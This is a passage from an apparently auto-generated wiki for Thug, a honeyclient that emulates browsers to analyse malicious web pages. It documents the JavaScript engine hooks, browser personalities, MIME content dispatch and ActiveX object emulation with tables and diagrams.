    MATCH -->|"No (next item)"| ITER
    DO --> CHK
    CHK -->|"Yes: too old"| UNDEF
    CHK -->|"No: available"| CHKITER
    CHKITER -->|"Yes: no iterator"| UNDEFITER
    CHKITER -->|"No: full support"| DO
```

Sources: [thug/DOM/JSEngine.py:174-193]()

### Version Thresholds by Browser

| Browser | Map/Set from | Map/Set iter from | WeakMap from | WeakSet from |
|---|---|---|---|---|
| IE | 11 | 100 (never) | 11 | 100 (never) |
| Chrome | 38 | 38 | 36 | 36 |
| Firefox | 13 | 13 | 6 | 34 |
| Safari | 8 | 9 | 8 | 9 |

A `min_*_iter` value of `100` effectively means the iterator/`forEach` is never available for that browser/object combination.

When a builtin is below the minimum version threshold, `undefine_object` sets it to `undefined` in the context. When only the iterator is below threshold, `undefine_object_iter` sets `prototype.forEach` to `undefined` while leaving the constructor intact.

Sources: [thug/DOM/JSEngine.py:174-193]()

---

## Hook Loading

`init_hooks(ctxt)` loads two categories of JavaScript hooks:

[thug/DOM/JSEngine.py:195-217]()

### 1. User-defined hooks

All `.js` files found in `thug.__hooks_path__` are sorted alphabetically and evaluated in order into the context. This allows custom hook scripts to extend or override browser behavior. If the directory does not exist, this step is skipped silently.

### 2. Built-in interception hooks

After user hooks, `init_hooks` loads `eval.js` and `write.js` from `thug.__scripts_path__`. These scripts wrap the global `eval` function and `document.write` to intercept their arguments before execution, enabling classification and logging of dynamically generated code.

Each interception script is evaluated with a format substitution that injects the symbol names obtained from `log.ThugLogging.eval_symbol` and `log.ThugLogging.write_symbol`.

For full details on what these hooks do with intercepted content, see [JavaScript Hooks (9.2)](#9.2).

**Diagram: Hook loading relationships**

```mermaid
flowchart LR
    IH["init_hooks(ctxt)"]
    HP["thug.__hooks_path__ / *.js"]
    EJS["thug.__scripts_path__ / eval.js"]
    WJS["thug.__scripts_path__ / write.js"]
    SYM["log.ThugLogging.eval_symbol\nlog.ThugLogging.write_symbol"]
    CTX["V8.JSContext.eval()"]

    IH -->|"sorted, alphabetical"| HP
    HP --> CTX
    IH --> EJS
    IH --> WJS
    SYM --> EJS
    SYM --> WJS
    EJS --> CTX
    WJS --> CTX
```

Sources: [thug/DOM/JSEngine.py:195-217]()

---

## Type Inspection Utilities

`JSEngine` provides two type-check helpers used throughout the rest of the codebase:

| Method | Signature | Purpose |
|---|---|---|
| `isJSFunction` | `isJSFunction(symbol)` | Returns `True` if `symbol` is a `V8.JSFunction` instance |
| `isJSObject` | `isJSObject(symbol)` | Returns `True` if `symbol` is a `V8.JSObject` instance |

Both dispatch to engine-specific methods via `getattr(self, f"is_{self.engine}_jsfunction", None)`.

[thug/DOM/JSEngine.py:248-260]()

These are called in multiple places:

- `Window.__getattr__` uses `isJSFunction` and `isJSObject` to decide whether to bind a symbol as a method or attribute.
- `DFT.get_event_handler` uses `isJSFunction` to detect whether an event handler value is already a JS callable.
- `Window.Timer.execute` uses `isJSFunction` to decide whether to call the timer callback directly or evaluate it as a code string.

Sources: [thug/DOM/Window.py:229-243](), [thug/DOM/DFT.py:291-292](), [thug/DOM/Window.py:104-107]()

---

## Integration with Window

The `Window` class does not create a context at construction time. It is created lazily on first access of the `context` property:

[thug/DOM/Window.py:1028-1035]()

On first access, `log.JSEngine.init_context(self)` is called with the `Window` instance, which:
1. Creates a `V8.JSContext` using `window` as the global object.
2. Loads all utility scripts into that context.
3. Binds engine symbols.

Subsequent accesses return the cached `self._context` directly. The context object is a Python context manager; `with self.context as ctx:` is the standard pattern used throughout `Window`, `DFT`, and `Timer` to execute JavaScript.

**Diagram: Window context lifecycle**

```mermaid
sequenceDiagram
    participant DFT as "DFT / Window.evalScript"
    participant WIN as "Window.context (property)"
    participant ENG as "log.JSEngine"
    participant V8 as "V8.JSContext"

    DFT->>WIN: "access self.context"
    alt "_context not in __dict__"
        WIN->>ENG: "init_context(window)"
        ENG->>V8: "V8.JSContext(window)"
        ENG->>V8: "eval utility scripts"
        ENG->>V8: "eval hooks"
        ENG-->>WIN: "self._context = log.JSEngine.context"
    end
    WIN-->>DFT: "return self._context"
    DFT->>V8: "with ctx: ctx.eval(script)"
```

Sources: [thug/DOM/Window.py:1028-1035](), [thug/DOM/JSEngine.py:106-113](), [thug/DOM/JSEngine.py:219-247]()

---

# Page: Browser Emulation

# Browser Emulation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/functional/test_brokenurl.py](tests/functional/test_brokenurl.py)
- [tests/functional/test_classifiers.py](tests/functional/test_classifiers.py)
- [tests/functional/test_image_processing.py](tests/functional/test_image_processing.py)
- [tests/functional/test_mimehandler.py](tests/functional/test_mimehandler.py)
- [tests/functional/test_misc_chrome.py](tests/functional/test_misc_chrome.py)
- [tests/functional/test_misc_firefox.py](tests/functional/test_misc_firefox.py)
- [tests/functional/test_misc_ie100.py](tests/functional/test_misc_ie100.py)
- [tests/functional/test_misc_ie110.py](tests/functional/test_misc_ie110.py)
- [tests/functional/test_misc_ie60.py](tests/functional/test_misc_ie60.py)
- [tests/functional/test_misc_ie70.py](tests/functional/test_misc_ie70.py)
- [tests/functional/test_misc_ie90.py](tests/functional/test_misc_ie90.py)
- [tests/functional/test_misc_safari.py](tests/functional/test_misc_safari.py)
- [tests/functional/test_screenshot.py](tests/functional/test_screenshot.py)
- [tests/functional/test_webtracking.py](tests/functional/test_webtracking.py)
- [tests/samples/misc/testHTMLAudioElement.html](tests/samples/misc/testHTMLAudioElement.html)
- [tests/samples/misc/testInsertAdjacentHTML5.html](tests/samples/misc/testInsertAdjacentHTML5.html)
- [thug/ActiveX/CLSID.py](thug/ActiveX/CLSID.py)
- [thug/ActiveX/modules/MicrosoftXMLHTTP.py](thug/ActiveX/modules/MicrosoftXMLHTTP.py)
- [thug/ActiveX/modules/ScriptingFileSystemObject.py](thug/ActiveX/modules/ScriptingFileSystemObject.py)
- [thug/ActiveX/modules/System/__init__.py](thug/ActiveX/modules/System/__init__.py)
- [thug/ActiveX/modules/TextStream.py](thug/ActiveX/modules/TextStream.py)
- [thug/ActiveX/modules/WScriptCollection.py](thug/ActiveX/modules/WScriptCollection.py)
- [thug/ActiveX/modules/WScriptNetwork.py](thug/ActiveX/modules/WScriptNetwork.py)
- [thug/ActiveX/modules/WScriptShell.py](thug/ActiveX/modules/WScriptShell.py)
- [thug/ActiveX/modules/WScriptShortcut.py](thug/ActiveX/modules/WScriptShortcut.py)
- [thug/ActiveX/modules/WinNTSystemInfo.py](thug/ActiveX/modules/WinNTSystemInfo.py)
- [thug/ActiveX/modules/__init__.py](thug/ActiveX/modules/__init__.py)
- [thug/DOM/CCInterpreter.py](thug/DOM/CCInterpreter.py)
- [thug/DOM/ClipboardData.py](thug/DOM/ClipboardData.py)
- [thug/DOM/Console.py](thug/DOM/Console.py)
- [thug/DOM/Crypto.py](thug/DOM/Crypto.py)
- [thug/DOM/External.py](thug/DOM/External.py)
- [thug/DOM/HTMLInspector.py](thug/DOM/HTMLInspector.py)
- [thug/DOM/History.py](thug/DOM/History.py)
- [thug/DOM/JSClass.py](thug/DOM/JSClass.py)
- [thug/DOM/MIMEHandler.py](thug/DOM/MIMEHandler.py)
- [thug/DOM/MimeType.py](thug/DOM/MimeType.py)
- [thug/DOM/MimeTypes.py](thug/DOM/MimeTypes.py)
- [thug/DOM/Personality.py](thug/DOM/Personality.py)
- [thug/DOM/Plugin.py](thug/DOM/Plugin.py)
- [thug/DOM/SchemeHandler.py](thug/DOM/SchemeHandler.py)
- [thug/DOM/Screen.py](thug/DOM/Screen.py)
- [thug/DOM/UserProfile.py](thug/DOM/UserProfile.py)
- [thug/DOM/W3C/Core/Attr.py](thug/DOM/W3C/Core/Attr.py)
- [thug/DOM/W3C/Core/CharacterData.py](thug/DOM/W3C/Core/CharacterData.py)
- [thug/DOM/W3C/Core/Document.py](thug/DOM/W3C/Core/Document.py)
- [thug/DOM/W3C/Core/DocumentFragment.py](thug/DOM/W3C/Core/DocumentFragment.py)
- [thug/DOM/W3C/Core/DocumentType.py](thug/DOM/W3C/Core/DocumentType.py)
- [thug/DOM/W3C/Core/Element.py](thug/DOM/W3C/Core/Element.py)
- [thug/DOM/W3C/Core/EntityReference.py](thug/DOM/W3C/Core/EntityReference.py)
- [thug/DOM/W3C/Core/NamedNodeMap.py](thug/DOM/W3C/Core/NamedNodeMap.py)
- [thug/DOM/W3C/Core/Node.py](thug/DOM/W3C/Core/Node.py)
- [thug/DOM/W3C/Core/ProcessingInstruction.py](thug/DOM/W3C/Core/ProcessingInstruction.py)
- [thug/DOM/W3C/Events/EventTarget.py](thug/DOM/W3C/Events/EventTarget.py)
- [thug/DOM/W3C/HTML/Dataset.py](thug/DOM/W3C/HTML/Dataset.py)
- [thug/DOM/W3C/HTML/HTMLBodyElement.py](thug/DOM/W3C/HTML/HTMLBodyElement.py)
- [thug/DOM/W3C/HTML/HTMLDocument.py](thug/DOM/W3C/HTML/HTMLDocument.py)
- [thug/DOM/W3C/HTML/HTMLElement.py](thug/DOM/W3C/HTML/HTMLElement.py)
- [thug/OS/Windows.py](thug/OS/Windows.py)

</details>



## Purpose and Scope

This page describes the browser emulation layer as an integrated whole: what each of the four subsystems does and how they cooperate to make Thug's execution environment behave like a real browser to malicious web content.

The four subsystems are:

1. **Personality** — selects a browser profile that controls user-agent strings, platform values, version numbers, and feature availability
2. **W3C DOM** — provides HTML/DOM objects that JavaScript can query and manipulate
3. **MIMEHandler** — routes fetched content to the correct handler based on Content-Type
4. **ActiveX** — emulates Windows COM/ActiveX objects instantiated via `new ActiveXObject(...)` in JavaScript

Each subsystem has a dedicated child page:
- [Browser Personalities](#5.1)
- [W3C DOM Implementation](#5.2)
- [MIME Content Handling](#5.3)
- [ActiveX Object Emulation](#5.4)

For the core analysis engine that calls into this layer, see [Core Analysis Engine](#4). For the plugin and hook mechanisms that extend the layer, see [Extensibility](#9).

---

## Layer Architecture

The browser emulation layer sits between the core analysis engine and the JavaScript execution context. Every DOM object construction, browser API call, or content type dispatch goes through one of these four subsystems.

**Diagram: Browser Emulation Layer — Components and Code Locations**

```mermaid
graph TD
    subgraph Core["Core Engine"]
        WIN["Window\nthug/DOM/Window.py"]
        DFT["DFT\nthug/DOM/DFT.py"]
    end

    subgraph BEL["Browser Emulation Layer"]
        PERS["Personality\nthug/DOM/Personality.py"]

        subgraph W3C_GROUP["W3C DOM  —  thug/DOM/W3C/"]
            JSCLS["JSClass\nthug/DOM/JSClass.py"]
            NODE["Node\nCore/Node.py"]
            ELEM["Element\nCore/Element.py"]
            HDOC["HTMLDocument\nHTML/HTMLDocument.py"]
            ET["EventTarget\nEvents/EventTarget.py"]
        end

        MIME["MIMEHandler\nthug/DOM/MIMEHandler.py"]

        subgraph AX_GROUP["ActiveX  —  thug/ActiveX/"]
            CLSID_R["CLSID registry\nCLSID.py"]
            AX_MODS["modules/\nMicrosoftXMLHTTP.py\nWScriptShell.py\nScriptingFileSystemObject.py\n..."]
        end
    end

    WIN --> PERS
    WIN --> W3C_GROUP
    WIN --> AX_GROUP
    DFT --> MIME
    PERS -->|"isIE() / browserMajorVersion / etc."| W3C_GROUP
    JSCLS --> NODE
    NODE --> ELEM
    ELEM --> HDOC
    NODE --> ET
    CLSID_R --> AX_MODS
```

Sources: [thug/DOM/Personality.py](), [thug/DOM/W3C/Core/Node.py](), [thug/DOM/W3C/Core/Element.py](), [thug/DOM/W3C/HTML/HTMLDocument.py](), [thug/DOM/W3C/Events/EventTarget.py](), [thug/DOM/MIMEHandler.py](), [thug/ActiveX/CLSID.py](), [thug/DOM/JSClass.py]()

---

## JSClass — DOM Object Foundation

All DOM objects exposed to JavaScript are rooted in `JSClass` ([thug/DOM/JSClass.py]()). It provides the Python–JavaScript bridge via:

| Attribute | Purpose |
|---|---|
| `__properties__` | Class-level dict of property descriptors |
| `__methods__` | Class-level dict of callable methods |
| `__watchpoints__` | Change watchers on property assignments |
| `__getattr__` | Property lookup fallback |
| `__str__` | Delegates to `toString()` for JS string coercion |

`Node` inherits from both `JSClass` and `EventTarget` ([thug/DOM/W3C/Core/Node.py:16-16]()), making every DOM node simultaneously a JavaScript-accessible object and an event listener target.

**Diagram: W3C DOM Class Hierarchy (key classes and files)**

```mermaid
graph TD
    JSCLS["JSClass\nthug/DOM/JSClass.py"]
    ET["EventTarget\nEvents/EventTarget.py"]
    NODE["Node\nCore/Node.py"]
    ECSS["ElementCSSInlineStyle\nStyle/CSS/ElementCSSInlineStyle.py"]
    ELEM["Element\nCore/Element.py"]
    DOC["Document\nCore/Document.py"]
    HDOC["HTMLDocument\nHTML/HTMLDocument.py"]
    HELEM["HTMLElement\nHTML/HTMLElement.py"]
    HBODY["HTMLBodyElement\nHTML/HTMLBodyElement.py"]

    JSCLS --> NODE
    ET --> NODE
    NODE --> ELEM
    ECSS --> ELEM
    ELEM --> HELEM
    HELEM --> HBODY
    NODE --> DOC
    DOC --> HDOC
```

Sources: [thug/DOM/JSClass.py](), [thug/DOM/W3C/Core/Node.py](), [thug/DOM/W3C/Core/Element.py](), [thug/DOM/W3C/Core/Document.py](), [thug/DOM/W3C/HTML/HTMLDocument.py](), [thug/DOM/W3C/HTML/HTMLElement.py](), [thug/DOM/W3C/HTML/HTMLBodyElement.py]()

---

## Browser Personalities

A personality is selected at session start by passing a string identifier to `thug.set_useragent()`. The `Personality` class in [thug/DOM/Personality.py]() exposes check methods used throughout the DOM layer during object construction:

| Method | Returns true for |
|---|---|
| `isIE()` | Internet Explorer |
| `isEdge()` | Microsoft Edge |
| `isChrome()` | Google Chrome |
| `isFirefox()` | Mozilla Firefox |
| `isSafari()` | Apple Safari |
| `isWindows()` | Windows OS personalities |
| `browserMajorVersion` | Integer major version number |

Available personalities include (as used in the functional test suite):

| Identifier | Browser / OS |
|---|---|
| `winxpie60` | IE 6.0 on Windows XP |
| `winxpie70` | IE 7.0 on Windows XP |
| `win7ie90` | IE 9.0 on Windows 7 |
| `win7ie100` | IE 10.0 on Windows 7 |
| `win10ie110` | IE 11.0 on Windows 10 |
| `win7chrome49` | Chrome 49 on Windows 7 |
| `linuxfirefox40` | Firefox 40 on Linux |
| `win7firefox3` | Firefox 3 on Windows 7 |
| `osx10safari5` | Safari 5 on OS X 10 |
| `ipadsafari9` | Safari 9 on iPad |
| `osx11safari14` | Safari 14 on OS X 11 |

For full details on personality profile files and the `CCInterpreter` for IE conditional comments, see [Browser Personalities](#5.1).

Sources: [thug/DOM/Personality.py](), [tests/functional/test_misc_ie60.py:13-17](), [tests/functional/test_misc_ie90.py:13-21](), [tests/functional/test_misc_chrome.py:13-16](), [tests/functional/test_misc_firefox.py:13-14](), [tests/functional/test_misc_safari.py:13-14]()

---

## Personality-Driven DOM Initialization

Every DOM class with browser-specific behavior follows the same pattern: during `__init__`, a private `__init_*_personality()` method reads `log.ThugOpts.Personality` and conditionally assigns methods and properties appropriate for the active browser and version.

**Diagram: Personality Dispatch Pattern — Methods Assigned Per Browser**

```mermaid
flowchart TD
    OPTS["log.ThugOpts.Personality"]

    OPTS -->|"isIE()"| IE_BR["IE branch"]
    OPTS -->|"isFirefox()"| FF_BR["Firefox branch"]
    OPTS -->|"isChrome()"| CH_BR["Chrome branch"]
    OPTS -->|"isSafari()"| SA_BR["Safari branch"]

    IE_BR --> N_IE["Node\napplyElement\ncompareDocumentPosition (browserMajorVersion >= 9)"]
    IE_BR --> E_IE["Element\nclearAttributes\nquerySelectorAll / querySelector (v8+)\nclassList / msMatchesSelector (v9+)"]
    IE_BR --> H_IE["HTMLDocument\ncompatible / createStyleSheet (v less than 11)\nall / msHidden / msVisibilityState"]
    IE_BR --> ET_IE["EventTarget\nattachEvent / detachEvent (v less than 11)\naddEventListener / removeEventListener (v8+)"]

    FF_BR --> E_FF["Element\nquerySelectorAll / querySelector\nmozMatchesSelector\nmatches (v34+)"]
    FF_BR --> H_FF["HTMLDocument\ncreateHTMLDocument\nmozHidden / mozVisibilityState"]
    FF_BR --> ET_FF["EventTarget\naddEventListener / removeEventListener"]

    CH_BR --> E_CH["Element\nquerySelectorAll / querySelector\nwebkitMatchesSelector\nmatches (v34+)"]
    CH_BR --> H_CH["HTMLDocument\nall / webkitHidden / webkitVisibilityState"]

    SA_BR --> E_SA["Element\ngetElementsByClassName\nwebkitMatchesSelector (v5+)\nmatches (v7+)"]
```

The `browserMajorVersion` integer is used for fine-grained version guards. For example, `compareDocumentPosition` is added to `Node` only on IE 9 and later ([thug/DOM/W3C/Core/Node.py:64-69]()), and `attachEvent`/`detachEvent` are present only on IE older than version 11 ([thug/DOM/W3C/Events/EventTarget.py:36-38]()).

A notable IE-specific property is `documentMode` on `HTMLDocument`, which computes the effective rendering mode from `X-UA-Compatible` meta tags ([thug/DOM/W3C/HTML/HTMLDocument.py:329-368]()). The `write()` method ([thug/DOM/W3C/HTML/HTMLDocument.py:383-469]()) not only appends HTML to the document tree but calls `handle_<tag>()` on the active `DFT` instance for each newly injected `<script>`, `<object>`, `<iframe>`, and similar element.

For comprehensive documentation of the DOM class hierarchy and individual properties, see [W3C DOM Implementation](#5.2).

Sources: [thug/DOM/W3C/Core/Node.py:47-79](), [thug/DOM/W3C/Core/Element.py:34-93](), [thug/DOM/W3C/Core/Document.py:23-60](), [thug/DOM/W3C/HTML/HTMLDocument.py:43-97](), [thug/DOM/W3C/HTML/HTMLElement.py:29-45](), [thug/DOM/W3C/Events/EventTarget.py:19-66]()

---

## MIME Content Handling

`MIMEHandler` ([thug/DOM/MIMEHandler.py]()) is a `dict` subclass that maps Content-Type strings to handler callables. It is consulted after every successful HTTP fetch.

### Handler Lookup

`get_handler(key)` ([thug/DOM/MIMEHandler.py:565-569]()) strips charset and other parameters from the Content-Type before the dict lookup (e.g., `text/html; charset=utf-8` → `text/html`). If the type is not registered, `__missing__` logs the unknown type and returns `passthrough`.

### Handler Return Semantics

| Return value | Meaning |
|---|---|
| `True` | Content is handled; stop processing |
| `False` | This handler declined; try the next one via `handle_fallback` |
| `None` (handler registered as `None`) | Content requires further pipeline processing (HTML parsing, JS execution) |

### Registered Handlers

| Content-Type(s) | Handler | Effect |
|---|---|---|
| `text/html`, `text/javascript`, `application/javascript`, `application/x-javascript`, `text/css`, `application/hta` | `None` | Passes to HTML parser / JS engine |
| `text/plain`, `application/octet-stream` | `handle_fallback` | Tries each handler in `self.handlers` in order |
| `application/zip` | `handle_zip` | Unpacks, logs samples, evaluates `.js` entries in a new Window context |
| `application/rar`, `application/x-rar-compressed` | `handle_rar` | Unpacks archive, logs each sample |
| `application/x-java-jnlp-file` | `handle_java_jnlp` | Parses JNLP XML, fetches JAR files using a Java-style `User-Agent` |
| `application/json` | `handle_json` | Parses JSON dict, follows any `@content.downloadUrl` key as a redirect |
| `image/bmp`, `image/gif`, `image/jpeg`, `image/png`, `image/tiff` | `handle_image` | OCR via `pytesseract`; calls `image_hook` PyHook if registered |
| `image/svg+xml` | `handle_svg_xml` | Parses SVG with BeautifulSoup, evaluates each `<script>` element |
| All other types in `mimetypes` tuple | `passthrough` | Returns `True`, no further processing |

**Diagram: MIMEHandler Dispatch Flow**

```mermaid
flowchart TD
    RESPONSE["HTTP response\nContent-Type header value"] --> GH["MIMEHandler.get_handler(key)\nMIMEHandler.py:565"]
    GH -->|"strip params, dict lookup"| HV{"handler value"}
    HV -->|"None"| PROC["Further pipeline processing\nHTML parse or JS eval"]
    HV -->|"passthrough()"| STOP["Return True — stop"]
    HV -->|"handle_fallback"| FB["Try each handler\nin self.handlers list"]
    HV -->|"handle_zip"| ZIP["Unpack ZIP\nlog samples, eval .js"]
    HV -->|"handle_rar"| RAR["Unpack RAR\nlog samples"]
    HV -->|"handle_java_jnlp"| JNLP["Parse JNLP XML\nfetch JARs via navigator.fetch"]
    HV -->|"handle_json"| JSON["Parse JSON dict\nfollow downloadUrl keys"]
    HV -->|"handle_image"| IMG["OCR via pytesseract\nimage_hook if enabled"]
    HV -->|"handle_svg_xml"| SVG["Eval script elements\nembedded in SVG"]
    GH -->|"unknown type — __missing__"| STOP
```

### OCR and Image Hook Flags

Image processing involves two independent gates ([thug/DOM/MIMEHandler.py:289-299]()):

- `image_ocr_enabled` — set to `True` if `PIL` and `pytesseract` are importable at startup
- `image_hook_enabled` — set to `True` only if a `handle_image` PyHook is registered via `init_pyhooks()`

Both flags are checked before any image work is performed ([thug/DOM/MIMEHandler.py:311-333]()).

### PyHooks Extensibility

`init_pyhooks()` ([thug/DOM/MIMEHandler.py:241-258]()) loads `MIMEHandler` hooks from `log.PyHooks["MIMEHandler"]` and binds them as methods. This allows adding new MIME type handlers without modifying core code. See [Extensibility](#9) for the full PyHooks mechanism.

Sources: [thug/DOM/MIMEHandler.py]()

---

## ActiveX Object Emulation

When JavaScript in an IE-personality context calls `new ActiveXObject("Msxml2.XMLHTTP")`, Thug looks up the ProgID (or CLSID GUID) in the `CLSID` list ([thug/ActiveX/CLSID.py]()) and returns an emulated Python object with the matching properties and methods.

### CLSID Registry Entry Structure

Each entry in `CLSID` is a plain `dict`:

| Key | Type | Purpose |
|---|---|---|
| `id` | tuple of strings | COM CLSIDs (GUIDs) for lookup by CLSID value |
| `name` | tuple of lowercase strings | ProgIDs for lookup by programmatic name |
| `attrs` | dict | Initial attribute values (object properties) |
| `funcattrs` | dict | Maps attribute names to setter functions called on property assignment |
| `methods` | dict | Maps method names to Python callables |

The `MicrosoftXMLHTTP` entry ([thug/ActiveX/CLSID.py:676-731]()) illustrates a complete entry: `name` covers `"msxml2.xmlhttp"`, `"microsoft.xmlhttp"`, `"msxml2.xmlhttp.6.0"`, and `"winhttp.winhttprequest.5.1"`; `attrs` includes `readyState`, `status`, `responseText`, `responseHeaders`, `onreadystatechange`, and more; `methods` maps `open`, `send`, `abort`, `setRequestHeader`, `addEventListener`, and others.

### Key Emulated Objects

| ProgID(s) | Module file | Capability |
|---|---|---|
| `msxml2.xmlhttp`, `microsoft.xmlhttp`, `msxml2.xmlhttp.6.0` | `MicrosoftXMLHTTP.py` | `open()` / `send()` / response dispatch |
| `microsoft.xmldom`, `msxml2.domdocument.3.0` | `MicrosoftXMLDOM.py` | XML DOM with `loadXML()`, `createElement()` |
| `msxml2.domdocument`, `msxml2.domdocument.6.0` | `MSXML2DOMDocument.py` | Extended XML DOM |
| `wscript.shell` | `WScriptShell.py` | `Run()`, `Exec()`, `ExpandEnvironmentStrings()`, registry |
| `scripting.filesystemobject` | `ScriptingFileSystemObject.py` | `CreateTextFile()`, `OpenTextFile()`, `GetFile()` |
| `adodb.stream` | `AdodbStream.py` | Binary stream `Read()`, `Write()`, `SaveToFile()` |
| `acropdf.pdf` | `AcroPDF.py` | Adobe Reader version reporting |
| Shockwave Flash CLSIDs | `ShockwaveFlash9/10/11/12.py` | Flash version reporting |
| `wscript.network` | `WScriptNetwork.py` | Computer name, domain, username |
| `wintnt.systeminfo` | `WinNTSystemInfo.py` | OS and hardware fingerprinting |

**Diagram: ActiveX — JavaScript Call to Python Module Function**

```mermaid
flowchart LR
    JS["new ActiveXObject(progid)\nJavaScript in Window context"] --> LOOKUP["CLSID list lookup\nthug/ActiveX/CLSID.py"]
    LOOKUP -->|"match by name or id"| ENTRY["Entry dict\nattrs + funcattrs + methods"]
    ENTRY -->|"methods dict"| XMLHTTP["MicrosoftXMLHTTP\n.open() / .send()"]
    ENTRY -->|"methods dict"| WSCRIPT["WScriptShell\n.Run() / .Exec()"]
    ENTRY -->|"methods dict"| FSO["ScriptingFileSystemObject\n.CreateTextFile() / .OpenTextFile()"]
    XMLHTTP -->|"calls"| NAV["Window._navigator.fetch()\nthug/DOM/Navigator.py"]
    XMLHTTP -->|"on response"| MIME2["MIMEHandler.get_handler()\nthug/DOM/MIMEHandler.py"]
    WSCRIPT -->|"logs"| LOG["ThugLogging\nadd_behavior_warn\nlog_exploit_event"]
    FSO -->|"logs"| LOG
```

The `send()` function in `MicrosoftXMLHTTP` ([thug/ActiveX/modules/MicrosoftXMLHTTP.py:68-158]()) performs the actual HTTP request via `window._navigator.fetch()`, then inspects the response Content-Type. If the response is `text/javascript` or `text/html`, it constructs a new `Window` and `DFT` pair and calls `dft.run()` to process the returned content.

For full ActiveX documentation, see [ActiveX Object Emulation](#5.4).

Sources: [thug/ActiveX/CLSID.py](), [thug/ActiveX/modules/MicrosoftXMLHTTP.py](), [thug/ActiveX/modules/WScriptShell.py](), [thug/ActiveX/modules/ScriptingFileSystemObject.py]()

---

## How the Components Work Together

The four subsystems are not independent; they interact continuously during a single page analysis. The diagram below traces a typical IE-personality exploit scenario that exercises all four layers.

**Diagram: Cross-Component Interaction During Analysis**

```mermaid
sequenceDiagram
    participant API as "ThugAPI / DFT (thug/DOM/DFT.py)"
    participant PERS as "Personality (thug/DOM/Personality.py)"
    participant HDOC as "HTMLDocument (HTML/HTMLDocument.py)"
    participant AX as "CLSID (thug/ActiveX/CLSID.py)"
    participant XMLHTTP as "MicrosoftXMLHTTP (modules/MicrosoftXMLHTTP.py)"
    participant MIME as "MIMEHandler (thug/DOM/MIMEHandler.py)"

    API->>PERS: "set_useragent(win7ie90)"
    PERS-->>API: "isIE()=True, browserMajorVersion=9"

    API->>HDOC: "DOM constructed with IE9 personality\n(createStyleSheet, all, documentMode active)"

    note over HDOC: "JS executes: document.write(html)"
    HDOC->>API: "handle_script(tag) — DFT dispatches"

    note over API: "JS executes: new ActiveXObject(msxml2.xmlhttp)"
    API->>AX: "lookup name=msxml2.xmlhttp"
    AX-->>API: "object with open/send/setRequestHeader..."

    API->>XMLHTTP: "obj.open(GET, url); obj.send()"
    XMLHTTP->>MIME: "get_handler(text/javascript)"
    MIME-->>XMLHTTP: "None — requires further processing"
    XMLHTTP->>API: "new Window + DFT(window).run()"
```

The four integration points that connect the subsystems:

| Integration | Mechanism |
|---|---|
| Personality → DOM | Every DOM class reads `log.ThugOpts.Personality` during `__init__` to install browser-appropriate methods |
| DOM → DFT | `HTMLDocument.write()` calls `handle_<tag>()` on the active `DFT` for each element written dynamically |
| ActiveX → Navigator | ActiveX network methods call `window._navigator.fetch()` for actual HTTP requests |
| Navigator/ActiveX → MIMEHandler | After each fetch, Content-Type selects the handler; `None` signals the response must enter the JS/HTML pipeline |

Sources: [thug/DOM/W3C/HTML/HTMLDocument.py:383-469](), [thug/ActiveX/modules/MicrosoftXMLHTTP.py:68-158](), [thug/DOM/MIMEHandler.py:565-569](), [thug/DOM/W3C/Core/Node.py:47-79](), [thug/DOM/W3C/Events/EventTarget.py:19-66]()

---

# Page: Browser Personalities

# Browser Personalities

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.readthedocs.yaml](.readthedocs.yaml)
- [README.rst](README.rst)
- [docs/source/conf.py](docs/source/conf.py)
- [docs/source/requirements.txt](docs/source/requirements.txt)
- [tests/functional/test_classifiers.py](tests/functional/test_classifiers.py)
- [tests/functional/test_misc_chrome.py](tests/functional/test_misc_chrome.py)
- [tests/functional/test_misc_firefox.py](tests/functional/test_misc_firefox.py)
- [tests/functional/test_misc_ie100.py](tests/functional/test_misc_ie100.py)
- [tests/functional/test_misc_ie110.py](tests/functional/test_misc_ie110.py)
- [tests/functional/test_misc_ie60.py](tests/functional/test_misc_ie60.py)
- [tests/functional/test_misc_ie70.py](tests/functional/test_misc_ie70.py)
- [tests/functional/test_misc_ie90.py](tests/functional/test_misc_ie90.py)
- [tests/functional/test_misc_safari.py](tests/functional/test_misc_safari.py)
- [tests/functional/test_webtracking.py](tests/functional/test_webtracking.py)
- [tests/samples/misc/testHTMLAudioElement.html](tests/samples/misc/testHTMLAudioElement.html)
- [thug/DOM/CCInterpreter.py](thug/DOM/CCInterpreter.py)
- [thug/DOM/ClipboardData.py](thug/DOM/ClipboardData.py)
- [thug/DOM/Console.py](thug/DOM/Console.py)
- [thug/DOM/Crypto.py](thug/DOM/Crypto.py)
- [thug/DOM/External.py](thug/DOM/External.py)
- [thug/DOM/History.py](thug/DOM/History.py)
- [thug/DOM/JSClass.py](thug/DOM/JSClass.py)
- [thug/DOM/MimeType.py](thug/DOM/MimeType.py)
- [thug/DOM/MimeTypes.py](thug/DOM/MimeTypes.py)
- [thug/DOM/Personality.py](thug/DOM/Personality.py)
- [thug/DOM/Plugin.py](thug/DOM/Plugin.py)
- [thug/DOM/SchemeHandler.py](thug/DOM/SchemeHandler.py)
- [thug/DOM/Screen.py](thug/DOM/Screen.py)
- [thug/DOM/UserProfile.py](thug/DOM/UserProfile.py)
- [thug/__init__.py](thug/__init__.py)
- [tools/README.md](tools/README.md)

</details>



This page covers the Personality system: how Thug selects and loads browser profile data from JSON files, the `Personality` class that exposes that data, the `JSClass` base used by all DOM objects, and the `CCInterpreter` that processes IE conditional comments. For how personality data is used in HTTP request headers, see [HTTP Session and Networking](#4.3). For how the `Navigator` object exposes personality data to JavaScript, see [Core Analysis Engine](#4).

---

## Overview

Thug simulates a specific browser and OS combination for each analysis run. The active personality controls the `User-Agent` string sent in HTTP requests, the values JavaScript sees for `navigator.*` properties, available browser-specific DOM methods, IE conditional-comment variable values, and Windows shell/folder paths available to ActiveX emulation.

The system has three components:

1. **JSON profile files** — one file per supported browser/OS combination, stored under the personalities configuration directory.
2. **`Personality` class** — loads all JSON files and exposes typed accessors.
3. **`CCInterpreter` class** — transforms IE conditional-comment syntax using personality data before the JS engine sees the code.

---

## Configuration Path

Personality files are resolved at import time through the path precedence chain defined in [thug/\_\_init\_\_.py:21]():

```
__personalities_path__ = os.path.join(__configuration_path__, "personalities")
```

`__configuration_path__` resolves in order: `/etc/thug` → user config dir → package default (`thug/conf`). The resolved personalities directory is stored on the `log` object as `log.personalities_path` and read by `Personality.__init__`.

**Sources:** [thug/\_\_init\_\_.py:10-25](), [thug/DOM/Personality.py:31-54]()

---

## JSON Profile Format

